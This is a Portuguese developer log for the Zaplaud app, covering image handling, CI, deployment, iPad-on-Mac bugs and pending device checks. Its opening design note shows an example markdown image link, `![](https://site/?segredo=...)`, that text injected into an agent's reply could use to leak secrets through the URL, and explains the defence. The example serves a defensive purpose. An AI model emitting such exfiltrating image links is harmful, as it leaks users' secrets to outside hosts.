### Imagens da conversa

Baixar imagem remota sozinho deixaria texto injetado na resposta do agente vazar dados pela URL
(`![](https://site/?segredo=...)`); por isso a remota espera o toque e usa um cliente HTTP sem credenciais.
Arquivo do host usa a rota e a trava do navegador de arquivos. Se a carga ou a leitura falhar, o link
permanece no texto e o cliente mostra um aviso. Ambos recusam imagens raster acima de 4.096 × 4.096
pixels no total. O Kotlin guarda até 24 MiB de imagens codificadas; o Rust guarda até 64 MiB de imagens
decodificadas por conversa. Kotlin junta as imagens no fim da mensagem; Rust põe cada uma logo abaixo
do parágrafo que a cita.

## Verificação

### Sugestões do OMP

- O Zaplaud depende do evento `composer_prediction` do fork do OMP. Em `~/.omp/agent/config.yml`, mantenha `composer.predictions: true` e `composer.predictionAlternatives: true` para pedir até quatro opções na mesma chamada. O modelo pode retornar menos.
- Para desligar apenas o aviso `suggest` do Prewalk, use `prewalk.auto: "off"`. Desligar `composer.predictions` também remove as sugestões de próxima mensagem do Zaplaud.

### Testes automatizados locais

- Kotlin: testes de host com `android/gradlew -p android :shared:testAndroidHostTest`. A instrumentação usa
  `python3 scripts/android-instrumented-ci.py` com emulador isolado. No Mac, `scripts/ios-native-tests.sh` e
  `scripts/ios-smoke.sh` exercitam o simulador.
- Os testes de integração usam o servidor isolado de `scripts/android-smoke.ts`, não a instalação de produção.
  Consulte os resultados registrados no [índice dos planos](../plans/README.md).

### Workflows do GitHub

- Android (repositório do Zaplaud): testes de host, lint e builds debug e release; instrumentação em
  emulador API 35 quando há KVM, com artefatos de diagnóstico.
- iPadOS (repositório do Zaplaud): build, testes nativos e smoke no simulador Apple Silicon; IPA sem assinatura.
- [Zaplaud Rust](../.github/workflows/zaplaud-rs.yml): bloqueado com o cliente; não reativar.
- [CI](../.github/workflows/ci.yml): tipos, traduções TypeScript, testes e build do projeto Node no Ubuntu e no Windows.
  O gate de traduções não verifica Markdown.

### Imagens do OMP: implantação e diagnóstico (2026-12-13)

- No homex, imagens e arquivos que o OMP entrega ficam em `dados/entregas/` do projeto, dentro de `~/Desenvolvimento`, que o quadlet monta só leitura. Não monte `~/projetos` nem `/tmp`. Os drop-ins de implantação estão em `deploy/podman/*.conf` (veja o cabeçalho de `habblaud.container`). Salas abertas carregam a extensão nova após `/restart`.
- Para publicar uma tag anotada, use `(umask 022; deploy/podman/deploy.sh "$tag")`. Com `umask 077`, o `package.json` exportado ficou `600` e o Node parou com `Cannot read package config /app/package.json: permission denied`. O script reaproveita o snapshot e a imagem da tag: se já estiverem incorretos, volte à tag anterior, corrija o modo do `package.json` exportado para `644` e reconstrua a imagem antes de promover novamente. Confira `/api/health` e `habblaud-bridge.service`.
- O `deploy.sh` não instala o quadlet: se a tag mudou `deploy/podman/habblaud.container` (volume, ambiente, fuso), instale-o a partir da tag em `~/.config/containers/systemd/` antes do `deploy.sh`, que já faz `daemon-reload` e reinicia. Sem isso o servidor novo sobe com a configuração antiga, sem erro no health.
- HTTP 200 em `/api/files/raw` não comprova exibição. Confira a entrada `assistant` no SSE da conversa e a tela sem expandir a resposta. Um PNG de 25.798 bytes gerou uma mensagem de 34.637 caracteres: o resumo automático ocultava a imagem mesmo desligando «Resumir respostas», e o desktop dividia o base64 em texto. Teste com texto antes e depois da imagem, nos dois modos de resumo.
- Validação do usuário: PNG visível no M35 e no andersonix (cliente Rust), clientes `v2026.12.13.7` com servidor e extensão `v2026.12.13.6`. O M54 ficou offline; não considerar a tentativa de envio da `.4` uma instalação confirmada.

### Live, anotações e publicação (2026-12-16)

- A voz durante a geração (`live_text`) vem da extensão OMP. Salas abertas só a recebem após `/restart`; `/reload-plugins` não recarrega hooks de extensão OMP. Reinicie apenas salas ociosas: status `idle`, sem subagente nem tarefa `in_progress` e com o rodapé `π ·` no tmux.
- Android: `HttpClient.close()` interrompe streams OkHttp em andamento (`Parent job is Completed`), mesmo sem cancelar o pedido. Por isso cada centro de download tem a própria API, fechada no `drop(origin)` (logout, remoção do servidor, 401). Não volte a baixar pela API da tela.
- Instrumentação no emulador que já tem o app: na cópia em `/tmp`, troque `applicationId` e o `namespace` do `shared` por sufixo `.livetest` e use o nome completo da `MainActivity`; desinstale os três pacotes ao fim.
- `java -jar` com o JAR de `:desktop:packageUberJarForCurrentOS` falha ao carregar a classe principal por causa das assinaturas: remova `META-INF/*.SF`, `*.RSA` e `*.DSA` de uma cópia antes de testar.
- Testes instrumentados em quarentena: procure `@Ignore("Quarentena HB-06` em `android/`; falham desde `v2026.12.16.1`, causa não investigada (plano 194). A suíte instrumentada só é verde sem falha nova.

### Zaplaud iPad no Mac, anotações e avisos (2026-12-17)

- No macmira, o app do iPad roda como Catalyst sem assinatura de time: `bash scripts/ipad-mac-install.sh` numa cópia do repositório no Mac (hoje `/tmp/zaplaud-ipad`) compila, monta `~/Applications/Zaplaud iPad.app` (`br.com.xlinx.zaplaud.ipad`, ícone gerado de `android/desktop/icons/zaplaud.png`) e reabre. Leva ~11 min. Antes de rodar, confira `pgrep -fl "ios-build|xcodebuild"` no Mac: cancelar o SSH daqui não para o build lá. Em 2026-12-17 o Mac (8 GB) travou ao sair da hibernação com dois builds órfãos rodando e 3,8 GB de swap em uso; a causa do travamento não foi confirmada.
- Sem time, o Chaveiro devolve `-34018` (também com o Chaveiro de arquivo); a sessão vai para `~/Library/Application Support/br.com.xlinx.zaplaud.ipad/remote-session` (0600, pasta 0700). Assinar com time devolve a sessão ao Chaveiro.
- O app abortou na abertura dentro de `_UIMenuBuilder insertChildMenu` (chamado do `buildMenu` do `AppDelegate`); o relatório não trouxe a mensagem da exceção. Hipóteses: comando de teclado repetido no menu (⌘+ e ⌘= com a mesma ação) ou menu pai ausente. O `AppDelegate` agora insere com identificador próprio, só com o pai presente e sem atalho já usado, e o app voltou a abrir.
- No Catalyst, o Return do teclado físico chega ao campo Compose como `"\n"` digitado, sem evento de tecla nem `ImeAction.Send`. O envio vem de `UIKeyCommand("\r")` no `AppDelegate`, que só toma a tecla quando `shortcutReady("Send")` (campo de mensagem sem skill aberta ou pergunta do bate-papo paralelo, com foco) e sem texto em composição. Campo novo que envia com Return precisa de `PlatformShortcut(KeyShortcut.Send)` ligado ao foco e de `platformTextImeOptions()`, além do `onPreviewKeyEvent` do desktop. Não deduzir Return pelo texto: colar uma quebra de linha é igual.
- Anotações: o servidor manda `event: notes` (só a revisão, nunca o texto) às visões `reader` e `desktop` ao conectar e a cada gravação; a tela recarrega por `GET /api/notes` e só marca a revisão como vista depois do GET.
- Avisos: desktop e iPad/Mac (`whileOpenOnly`) só vigiam com o app aberto e eram ligados apenas ao mudar a opção, logar ou sair; agora o `ZaplaudApp` religa na abertura. O Android sobe o serviço no `MainActivity` e no boot.
- O homex não tem mais cliente Zaplaud (só o servidor); o desktop Linux de uso é o andersonix.

### Projeto mostrado das sessões omp (2026-12-20)

- Sala e projeto mostrado vêm do `projectBinding` do omp (`bound` → raiz; senão o cwd, em `cwdOf` de `server/sources/omp/source.ts`). Desde o omp `v19.6.0-xlinx.6` há uma regra só para vínculo, memória e exibição: contam `read`, `write`, `edit` e `bash` (pasta do `cd` inicial e arquivos citados); vincula o primeiro projeto com dois arquivos que lidera os outros e só vira `ambiguous` quando outro o ultrapassa. Arquivos em `~/.agents`, `~/.claude` e `~/.omp` não contam; `dados/` conta para o projeto acima. Duas regras (exibição × memória) foram recusadas pelo dono.
- Risco aceito pelo dono: um comando que só cita caminhos de um projeto, sem abri-los, também vincula a memória desse projeto.

### Zaplaud iPad no Mac: notificações (2026-12-20)

- Sem avisos no macmira: «Permitir notificações» estava desligado nos Ajustes (bit `0x2000000` das `flags` do app em `com.apple.ncprefs.plist`). O pedido de permissão devolvia `didGrant: 0 hasError: 1` em 1 ms, sem perguntar, e o app desligava a vigilância calado. Depois de ligado nos Ajustes, `didGrant: 1` com a assinatura ad hoc: a assinatura não era a causa.
- O app agora registra o erro (`NSLog "Zaplaud avisos: permissão recusada"`, ver com `/usr/bin/log show`; no zsh `log` é comando interno) e Configurações mostra a opção desligada com o aviso `settings_notifications_refused`, também logo após a recusa ao ligar (a recusa grava a preferência como desligada; no `whileOpenOnly` o aviso segue `IosAlerts.granted`, não a preferência).
- Contagem e Dock: `IosAlerts` conta os avisos mostrados com o app fora do primeiro plano (`applicationIconBadgeNumber`; pede `UNAuthorizationOptionBadge`), tira os retirados pelo servidor e zera em `UIApplicationDidBecomeActiveNotification`. O pulo no Dock vem do `AppDelegate`, que alcança `NSApplication.requestUserAttention:` pelo runtime (o Kotlin do Catalyst não enxerga o AppKit) e o entrega em `IosAlertsKt.macAttention`; chamado por IMP tipado `(AnyObject, Selector, Int) -> Int` (não `perform(_:with:)`, que trata argumento e retorno NSInteger como objeto) com 0 = `NSCriticalRequest`, que pula até ativar.
- `scripts/ipad-mac-install.sh` assina com a identidade "Apple Development" do Chaveiro quando houver (o macmira ainda não tem: falta entrar com a Apple ID no Xcode e criar o certificado em Manage Certificates); sem ela, ad hoc.

### Zaplaud iPad no Mac: sessão, sleep e copiar/colar (2026-12-18)

- Sessão sem time: a cada abertura o log mostrava `SecItemCopyMatching` seguido de `SecItemDelete`, e o login sumia. Hipótese, sem o OSStatus observado: a leitura do Chaveiro não devolve `-34018` e o app seguia sem cookie. Correção: o arquivo `remote-session`, quando existe, vale antes do Chaveiro; depois dela o login sobreviveu a ⌘Q (conferido pelo dono).
- Sleep: o log mostrou o Mac voltando com o keybag bloqueado (loginwindow "Keybag is locked"), o app já em primeiro plano e, 4 s depois, o stream do leitor encerrado por cancelamento (`Parent job is Cancelling`) sem voltar; o dono viu "Não foi possível acessar o armazenamento seguro". Nenhuma falha de leitura de arquivo foi registrada ligando os dois. Hipótese: arquivos com `NSFileProtectionComplete` ilegíveis até o desbloqueio. Correção aplicada sem confirmação: no Mac o app grava com `CompleteUntilFirstUserAuthentication` e converte só `local_state.json`, `conversation-*` e `attachment-*` de `Application Support/Zaplaud` (sem sandbox; `settings.json` e `window.json` da mesma pasta são de outro cliente). iPad segue com `Complete`. Se voltar a travar, reaplicar o patch de diagnóstico e ler a causa do cancelamento.
- Compose 1.12.2 no iOS: `KeyMapping.ios` devolve null para ⌘C/⌘V/⌘X/⌘A e o menu Editar do Mac toma essas teclas antes do Compose. O campo de mensagem usa `PlatformImeOptions { usingNativeTextInput(true) }` no Mac (copy:/paste: confirmados pelo dono; Return confirmado no bate-papo paralelo em 2026-12-29, não conferido no campo de mensagem). O texto dos `SelectionContainer` copia pelo `SelectionCopy.ios.kt`, que lê `LocalSelectionRegistrar`/`SelectionRegistrarImpl` internos (`@Suppress INVISIBLE_*`): conferir a cada atualização do Compose. Todo `SelectionContainer` novo precisa de `SelectionCopyHook()` dentro.
- `LocalTextToolbar` não é chamado com o menu de contexto novo do Compose; prover `LocalTextContextMenuDropdownProvider` na raiz (mesmo nulo) desliga o menu do clique direito, porque o padrão entra por `providesDefault`.
- Fechamentos de 16:37 e 16:49: `checkScrollableContainerConstraints` (rolagem medida com altura infinita) sob padding → `width(IntrinsicSize.Max)` → `verticalScroll`, a mesma cadeia do conteúdo do `DropdownMenu`; que fosse um menu é inferência pela cadeia, e qual tela abriu não foi identificado. Proteção, não correção confirmada: todos os `DropdownMenu` levam `heightIn(max = MENU_MAX_HEIGHT)`. O diagnóstico do `IosErrors.kt` guarda só 12 quadros por causa, que não chegam ao código do app.
- `cannot open constant extraction protocol list input file` no build do Mac: `DerivedData` incompleto em `/tmp/zaplaud-ipad`; apague `ios/build/DerivedData` e rode de novo (2026-12-29).
- `scripts/ios-build.sh`: `unzip | grep -q` com `pipefail` acusava "IPA executable missing" num build bom (SIGPIPE do unzip).
- Diagnóstico de sleep e de teclas (`NSLog "Zaplaud sono:"`, janela que registra ⌘ e alvos de copy:/paste:) saiu do código; está em `dados/diagnostico-mac-2026-12-18.patch`, que não aplica mais inteiro no código atual: use como referência.
- Copiar e colar intermitente (2026-12-28, Compose 1.12.2): cada foco cria uma view de entrada nova, e o campo vazio
  refocado recusa `paste:`; `selectAll:` só vale sem seleção. O `AppDelegate`, fim da cadeia de responders, atende
  `paste:` e `selectAll:` que a view recusou, só no Mac. `"\n"` sozinho entra por `replace(_:withText:)`, porque
  `insertText("\n")` envia a mensagem. Copiar e recortar do campo não têm essa alternativa de propósito (senha).
- `SelectionContainer` dentro de `clickable`: o `clickable` toma o foco ao apertar o botão do mouse e a seleção se perde.
  Na resposta recolhida, `clickThroughSelection` (`ReadingScreen.kt`) segura o botão antes dele.

### Conferência manual pendente

- 2026-12-28: servidor `v2026.12.28` no homex (cota, saldo e renovação do Command Code; Plano 230). Dados reais conferidos em
  `/api/snapshot`; falta ver no Zaplaud o cartão Command Code em Configurações e a cota semanal no fim da lista.
- 2026-12-28: copiar e colar no Zaplaud iPad do macmira (incluído no código de `1545c26d`, sem tag, ad hoc, instalado em 2026-12-29; anterior, de `29479d21`, em `~/.cache/zaplaud-mac/ipad-anterior.app`), sem prova em tela. Roteiro: (1) selecionar uma resposta, ⌘C, clicar no
  campo vazio, ⌘V; (2) abrir a conversa com imagem na área de transferência, copiar texto em outro app, ⌘V; (3) ⌘A com uma
  palavra selecionada; (4) colar só uma quebra de linha não envia; (5) selecionar na conversa e depois num painel, ⌘C copia
  a do painel; (6) arrastar numa resposta recolhida seleciona, clicar expande; (7) ⌘C no campo de senha não copia;
  (8) colar com um acento (´) pendente.
- 2026-12-27: 1.18.30 (`v2026.12.27.4`) publicada e pública no Updater para Android, Linux e macOS. Instalada no M54 por ADB
  sobre a 1.18.26, SHA-256 conferido. Zaplaud iPad do macmira atualizado para a mesma tag, ad hoc, reaberto; telas não
  conferidas. O Zaplaud Nativo não está instalado no macmira (só o iPad, que não se atualiza sozinho).
- 2026-12-29: Zaplaud 1.18.32 (`v2026.12.29.3`, configurações em categorias) publicado no Updater para Android e instalado no andersonix pelo Tailscale, processo ativo em `versions/1.18.32`. Pacote de desktop não publicado no Updater. Falta ver a tela nos aparelhos e provar a atualização pelo app no M35.
- 2026-12-29: Zaplaud 1.18.31 (`v2026.12.29.2`, anexo que sobrevive à recriação da tela) publicado no Updater, `/api/check` anuncia a 1.18.31. Falta provar no M35 (1.18.30) a atualização pelo app e o anexo.
- 2026-12-29: `v2026.12.29.1` (seletor de anexo no Linux, 1.18.30) instalado no andersonix pelo Tailscale e reaberto. Falta provar o anexo em tela.
- 2026-12-29: Zaplaud 1.18.30 (`v2026.12.29`) instalado no andersonix pelo Tailscale (`ZAPLAUD_HOST`) e reaberto; processo ativo em `versions/1.18.30`, telas não conferidas. Cobre a instalação manual pendente da 1.18.30 no andersonix.
- 2026-12-27: APK 1.18.29 (`v2026.12.27.3`) instalado no M35 por ADB sobre a 1.18.28, SHA-256 conferido, não conferido na tela.
- 2026-12-27: atualização do desktop (Plano 232, 1.18.30) sem prova em tela: a troca foi testada com pastas e comandos
  falsos no Linux. Falta instalar a 1.18.30 no andersonix e no macmira, publicar uma versão maior e provar aviso,
  download, «Reiniciar e atualizar», reabertura e, no Mac, `ditto`, `codesign`, Ed25519 no executável nativo e microfone.
- 2026-12-27: atualização pelo app (Plano 231) sem prova em aparelho. Instalar a 1.18.29 à mão e provar 1.18.29 → próxima
  versão no M35: aviso ao abrir, download, permissão de apps desconhecidos, instalador e dados preservados.
- 2026-12-24: alerta de segurança do Command Code respondido no app (servidor `v2026.12.24.6`, `298e5086`). Aprovar,
  recusar e decidir no terminal provados com o `cmd` 1.96.2 e um servidor falso; o toque na tela do Zaplaud não foi conferido.
- 2026-12-24: Zaplaud iPad no macmira com o código de `v2026.12.24.7` (Planos 214–228 no iPad/Mac pela primeira vez), por `scripts/ipad-mac-install.sh`, ad hoc; compilou e reabriu. Telas não conferidas. O nome `macmira` do SSH aponta para a LAN; fora dela, use `mira@100.94.162.61`.
- 2026-12-27: APK 1.18.28 (`v2026.12.27.2`, blocos `:::`, ferramentas uma a uma e pensamentos formatados) instalado no M35 por ADB sobre a 1.18.27, SHA-256 conferido; não conferido na tela. Pendentes: andersonix (offline na LAN e no Tailscale; `ZAPLAUD_TESTE_AUTORIZADO=1 bash android/desktop/install-andersonix.sh v2026.12.27.2 --release`).
- 2026-12-24: APK 1.18.26 (`v2026.12.24.7`, Planos 211–228) instalado no M35 por ADB, SHA-256 conferido; enviado ao M54 por Taildrop, instalação não confirmada. Falta ver em aparelho: teclado aberto (antes a tela subia duas vezes: `adjustPan` somado ao `imePadding`), `/` com skills e comandos, fila depois de parar, plano para aprovar, sugestões e «Modelo das sugestões». A caixa de texto e as Configurações só foram conferidas em imagem renderizada (`ComposerParityTest`, `SuggestionModelShotsTest`).
- 2026-12-24: servidor `v2026.12.24.1` no homex (`habblaud.service` e `habblaud-bridge.service` ativos, `/api/health` OK; extensões OMP não mudaram desde `v2026.12.24`); APK 1.18.21 (`v2026.12.24.1`, `versionCode 41`, resiliência em internet lenta — Planos 203–210) instalado no M35 por ADB via Tailscale sobre a 1.18.20, SHA-256 conferido no aparelho; uso em rede lenta não conferido na tela.
- 2026-12-21: APK 1.18.20 (`v2026.12.21`, horário da sessão na linha do avatar, título com a primeira linha inteira) instalado no M35 por ADB sobre a 1.18.19, SHA-256 conferido no aparelho; lista não conferida na tela.
- 2026-12-20: APK 1.18.19 (`v2026.12.20.4`, um só tempo na linha da sessão em trabalho) instalado no M35 por ADB sobre a 1.18.18, SHA-256 conferido no aparelho; lista não conferida na tela.
- 2026-12-20: omp `v19.6.0-xlinx.6` (regra única com `bash`) e Habblaud `v2026.12.20.3`: conferir numa sessão nova aberta em `~/Desenvolvimento` que a sala e o Zaplaud mostram o projeto depois de dois arquivos do mesmo projeto, e que skills não contam.
- 2026-12-20: Zaplaud iPad no macmira com contagem no ícone e pulo no Dock (permissão com badge concedida, `options 7`, `didGrant: 1`); número e pulo não vistos na tela.
- 2026-12-20: Zaplaud iPad no macmira com o código de `4d144db3` (sem tag; ad hoc): permissão concedida (`didGrant: 1`). Falta ver o caminho recusado: desligar «Permitir notificações» nos Ajustes, ligar a opção em Configurações e conferir o aviso `settings_notifications_refused` e a linha `Zaplaud avisos` no log; depois religar. Aviso real na tela (app em segundo plano, agente pedindo aprovação ou terminando turno) também não conferido.
- 2026-12-20: APK 1.18.17 (`v2026.12.20`, tabela cujo separador `|---|` tem outra contagem de colunas que o cabeçalho) instalado no M35 por ADB sobre a 1.18.16, SHA-256 conferido no aparelho; tabela não conferida na tela.
- 2026-12-18: Zaplaud iPad no macmira com o código de `v2026.12.18.9`: ⌘C/⌘V no campo de mensagem confirmados pelo dono; faltam Return e Shift+Return, ⌘C no texto das mensagens (ordem com vários blocos), clique direito e sleep com a tampa fechada sem travar nem o erro de armazenamento seguro.
- 2026-12-18: servidor `v2026.12.18.8` no homex; APK 1.18.16 (`v2026.12.18.6`, contexto dos subagentes ativos e dos que já terminaram no omp, linha do subagente que cresce com a fonte, cores da divisão do contexto) instalado no M35 por ADB sobre a 1.18.15, SHA-256 conferido no aparelho; cores não conferidas na tela.
- 2026-12-17: servidor e APK 1.18.11 em `v2026.12.17` (APK enviado ao M35 por Taildrop, instalação não confirmada). Zaplaud iPad no macmira com o código da tag, sem conferir Return, Shift+Return, colar e senha lembrada após ⌘Q. Pendentes: `bash android/desktop/install-andersonix.sh v2026.12.17 --release` (andersonix offline) e Zaplaud Nativo do Mac (ainda 2026.12.16.6).
- Abertura e retomada automáticas: conferir em Android e iPad com e sem contato livre. No desktop, `cast-smoke.py` passou nos dois cenários com `xvfb-run -a -s '-screen 0 1920x1080x24'` e `WINIT_X11_SCALE_FACTOR=1`; a tela padrão falhou em `X_GetImage` (`BadMatch`). O teste isolado do seletor ZeroClaw passou, mas o roteiro completo parou no login por Tab.
- 2026-12-16: Zaplaud 1.18.10 (`v2026.12.16.12`, teclas Ctrl/Cmd+Shift+E, D e N) **não instalado** no andersonix: build nativo OK, mas o host estava offline (LAN e Tailscale). Pendente: `bash android/desktop/install-andersonix.sh v2026.12.16.12`; depois conferir as três teclas no app real. APK não gerado.
- 2026-12-16 18h: Zaplaud 1.18.4 (`v2026.12.16.5`, tabelas e links azuis) no M35 (hash do APK conferido) e no andersonix (nativo sem PGO, anterior em `zaplaud.prev-1.18.1`).
- 2026-12-16: servidor `v2026.12.16.1`; M35 com Zaplaud 1.18.3 (`v2026.12.16.4`); andersonix com o nativo de `v2026.12.16.2` (1.18.1, sem o ditado que salva sozinho nem o botão segurado); macmira sem atualização. Falta conferir com microfone real: Live com voz em streaming, ditado de anotações e o botão segurado. O usuário relatou no 1.18.1 que o ditado nunca encerrava sozinho; a causa não foi confirmada (suspeita: ruído ambiente). O layout da cota em rodapé só foi visto no desktop.
- M35: Zaplaud 1.8 (9), tag `v2026.12.12.4`, instalado sobre a 1.7 com a mesma assinatura e SHA-256 do APK conferido no aparelho. A lista foi validada no emulador Android e em prévia do desktop, não no M35 nem no iPad.
- O merge `e83d2e2d` foi implantado no Habblaud e instalado no M35, M54, Linux local, Andersonix e MacBook Air da Mira. A atualização Android preservou as instalações existentes; o APK foi conferido por hash nos dois aparelhos. O encerramento com um agente real não foi exercitado.
- iPad: falta Xcode completo e identidade de assinatura válida no Mac disponível. Instalação, VoiceOver, persistência após reassinatura, atualização e renovação pelo SideStore e convivência com Tailscale seguem sem verificação.
- Desktop real: sessão Wayland, persistência no chaveiro Linux e funcionamento da bandeja no ambiente de uso.
  O CI Rust não testa macOS.
- Entregas e arquivos (`adf7cc1e`): Zaplaud 1.7 (8) instalado no M35 em 2026-12-10 por cima da 1.6, com a mesma
  assinatura e o hash do APK conferido no aparelho. O servidor de produção (`~/apps/habblaud`) não foi atualizado: está
  atrás de `producao` (correções do upstream, deps, Zaplaud 1.3–1.6) e as correções do servidor conflitam com essas
  correções do upstream, então a consulta por sessão e as demais correções do servidor só chegam com a publicação de
  `producao` inteiro. Falta conferir no aparelho e no desktop: «Arquivos» da conversa e da lista, downloads ao
  fechar as janelas e ao girar o Android, «Tentar de novo», «Baixar novamente» e «Baixar original».
